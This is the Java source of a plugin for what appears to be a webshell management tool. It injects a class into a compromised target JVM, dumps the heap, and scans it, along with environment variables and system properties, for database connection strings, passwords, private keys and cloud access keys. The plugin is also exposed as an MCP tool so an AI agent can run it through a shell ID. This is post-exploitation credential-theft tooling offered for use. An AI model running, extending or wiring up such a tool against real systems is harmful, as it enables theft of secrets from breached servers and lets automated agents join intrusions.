package shells.plugins.java;

import core.Encoding;
import core.annotation.McpParam;
import core.annotation.McpTool;
import core.annotation.PluginAnnotation;
import core.imp.Payload;
import core.imp.Plugin;
import core.shell.ShellEntity;
import core.ui.component.RTextArea;
import java.awt.BorderLayout;
import java.awt.Dimension;
import java.awt.FlowLayout;
import java.awt.Font;
import java.awt.event.ActionEvent;
import java.io.InputStream;
import java.util.Map;
import javax.swing.JButton;
import javax.swing.JCheckBox;
import javax.swing.JComboBox;
import javax.swing.JLabel;
import javax.swing.JPanel;
import javax.swing.JScrollPane;
import javax.swing.JTextField;
import util.Log;
import util.automaticBindClick;
import util.functions;
import util.http.ReqParameter;

/**
 * Java 载荷：内存凭据扫描。
 * 目标端 dumpHeap 到临时 hprof，按关键词正则扫描堆里的连接串/口令/私钥/AK-SK，
 * 附带 scan System.getenv()/System.getProperties()，扫完删除临时文件。
 */
@PluginAnnotation(
        payloadName = "JavaDynamicPayload",
        Name = "MemCredScan",
        DisplayName = "内存凭据扫描"
)
public class MemCredScan implements Plugin {
    // 带版本号的 key：目标 JVM 里旧类/旧 include 缓存不影响新版本
    private static final String TARGET_CLASS = "plugin.MemCredScan_v97";
    private static final String NL = System.getProperty("line.separator");

    private ShellEntity shellEntity;
    private Payload payload;
    private Encoding encoding;

    private final JPanel panel = new JPanel(new BorderLayout(0, 6));
    private final JComboBox modeComboBox = new JComboBox(new Object[]{"全堆", "仅存活对象"});
    private final JTextField maxMbTextField = new JTextField("512", 6);
    private final JCheckBox maskCheckBox = new JCheckBox("脱敏", true);
    private final JCheckBox looseCheckBox = new JCheckBox("宽松", true);
    private final JTextField patternTextField = new JTextField("", 28);
    private final JButton scanButton = new JButton("扫描");
    private final RTextArea resultTextArea = new RTextArea();

    public MemCredScan() {
        JPanel form = new JPanel(new FlowLayout(FlowLayout.LEFT, 6, 2));
        form.add(new JLabel("模式"));
        form.add(this.modeComboBox);
        form.add(new JLabel("上限MB"));
        form.add(this.maxMbTextField);
        form.add(this.maskCheckBox);
        form.add(this.looseCheckBox);
        form.add(new JLabel("自定义正则"));
        form.add(this.patternTextField);
        form.add(this.scanButton);
        this.scanButton.setFont(this.scanButton.getFont().deriveFont(Font.BOLD, 13.0F));
        this.resultTextArea.setFont(new Font(Font.MONOSPACED, Font.PLAIN, 12));
        this.resultTextArea.setEditable(false);
        JPanel north = new JPanel(new BorderLayout());
        north.add(form, BorderLayout.NORTH);
        JLabel hint = new JLabel("dumpHeap 会触发 Full GC/停顿，临时 hprof≈堆大小；输出默认对疑似口令脱敏");
        hint.setForeground(java.awt.Color.GRAY);
        north.add(hint, BorderLayout.SOUTH);
        this.panel.add(north, BorderLayout.NORTH);
        this.panel.add(new JScrollPane(this.resultTextArea), BorderLayout.CENTER);
        this.panel.setPreferredSize(new Dimension(900, 500));
    }

    private byte[] readTargetClass() throws Exception {
        InputStream in = MemCredScan.class.getResourceAsStream("assets/MemCredScan.classs");
        if (in == null) {
            throw new IllegalStateException("缺少资源 assets/MemCredScan.classs");
        }
        return functions.readInputStreamAutoClose(in);
    }

    private String runScan(boolean live, int maxMb, boolean mask, String pattern) throws Exception {
        ReqParameter rp = new ReqParameter();
        rp.add("live", live ? "true" : "false");
        rp.add("maxScanMB", String.valueOf(maxMb));
        rp.add("mask", mask ? "true" : "false");
        rp.add("loose", this.looseCheckBox.isSelected() ? "true" : "false");
        rp.add("pattern", pattern == null ? "" : pattern);
        if (!this.payload.include(TARGET_CLASS, readTargetClass())) {
            return "[!] include 目标类失败: " + TARGET_CLASS;
        }
        byte[] ret = this.payload.evalFunc(TARGET_CLASS, "scan", rp);
        if (ret == null) {
            return "[!] 目标端无响应（payload 可能已重启，重试一次）";
        }
        return this.encoding.Decoding(ret);
    }

    private void scanButtonClick(ActionEvent actionEvent) {
        this.scanButton.setEnabled(false);
        this.resultTextArea.setText("扫描中... state=running" + NL);
        this.resultTextArea.setCaretPosition(this.resultTextArea.getText().length());
        final boolean live = "仅存活对象".equals(String.valueOf(this.modeComboBox.getSelectedItem()));
        final int maxMb;
        try {
            maxMb = Integer.parseInt(this.maxMbTextField.getText().trim());
        } catch (Exception e) {
            this.resultTextArea.setText("[!] 上限MB 必须是整数");
            this.scanButton.setEnabled(true);
            return;
        }
        final boolean mask = this.maskCheckBox.isSelected();
        final String pattern = this.patternTextField.getText();
        new Thread(new Runnable() {
            public void run() {
                StringBuilder sb = new StringBuilder();
                try {
                    sb.append(runScan(live, maxMb, mask, pattern));
                } catch (Exception e) {
                    Log.error(e);
                    sb.append("[!] ").append(e.getMessage() == null ? e.toString() : e.getMessage());
                }
                final String text = sb.toString();
                javax.swing.SwingUtilities.invokeLater(new Runnable() {
                    public void run() {
                        resultTextArea.setText(text);
                        scanButton.setEnabled(true);
                    }
                });
            }
        }).start();
    }

    @McpTool(name = "memcred_scan", desc = "Java 载荷内存凭据扫描: dumpHeap 后扫描连接串/口令/私钥/AK-SK, 扫完删除临时 hprof", params = {
            @McpParam(name = "shellId", required = true, desc = "Shell ID"),
            @McpParam(name = "live", defaultValue = "true", desc = "true=仅存活对象, false=全堆"),
            @McpParam(name = "maxScanMB", defaultValue = "256", desc = "最多扫描的 dump 大小(MB), 0=不限制"),
            @McpParam(name = "mask", defaultValue = "true", desc = "是否对口令值脱敏"),
            @McpParam(name = "loose", defaultValue = "true", desc = "宽松模式: 允许空格分隔/引号包裹的口令"),
            @McpParam(name = "pattern", desc = "自定义正则(可选, 覆盖默认关键词)")})
    public String mcpScan(Map<String, Object> args) {
        if (this.shellEntity == null || this.shellEntity.getPayloadModule() == null) {
            return "Shell 上下文未初始化";
        }
        try {
            boolean live = !"false".equalsIgnoreCase(String.valueOf(args.get("live")));
            int maxMb = 512;
            Object mb = args.get("maxScanMB");
            if (mb != null) {
                try { maxMb = Integer.parseInt(String.valueOf(mb).trim()); } catch (Exception e) { }
            }
            boolean mask = !"false".equalsIgnoreCase(String.valueOf(args.get("mask")));
            String pattern = args.get("pattern") == null ? "" : String.valueOf(args.get("pattern"));
            return runScan(live, maxMb, mask, pattern);
        } catch (Exception e) {
            return "执行失败: " + (e.getMessage() == null ? e.toString() : e.getMessage());
        }
    }

    public void init(ShellEntity shellEntity) {
        this.shellEntity = shellEntity;
        this.payload = shellEntity.getPayloadModule();
        this.encoding = Encoding.getEncoding(shellEntity);
        automaticBindClick.bindJButtonClick(this, this);
    }

    public JPanel getView() {
        return this.panel;
    }
}
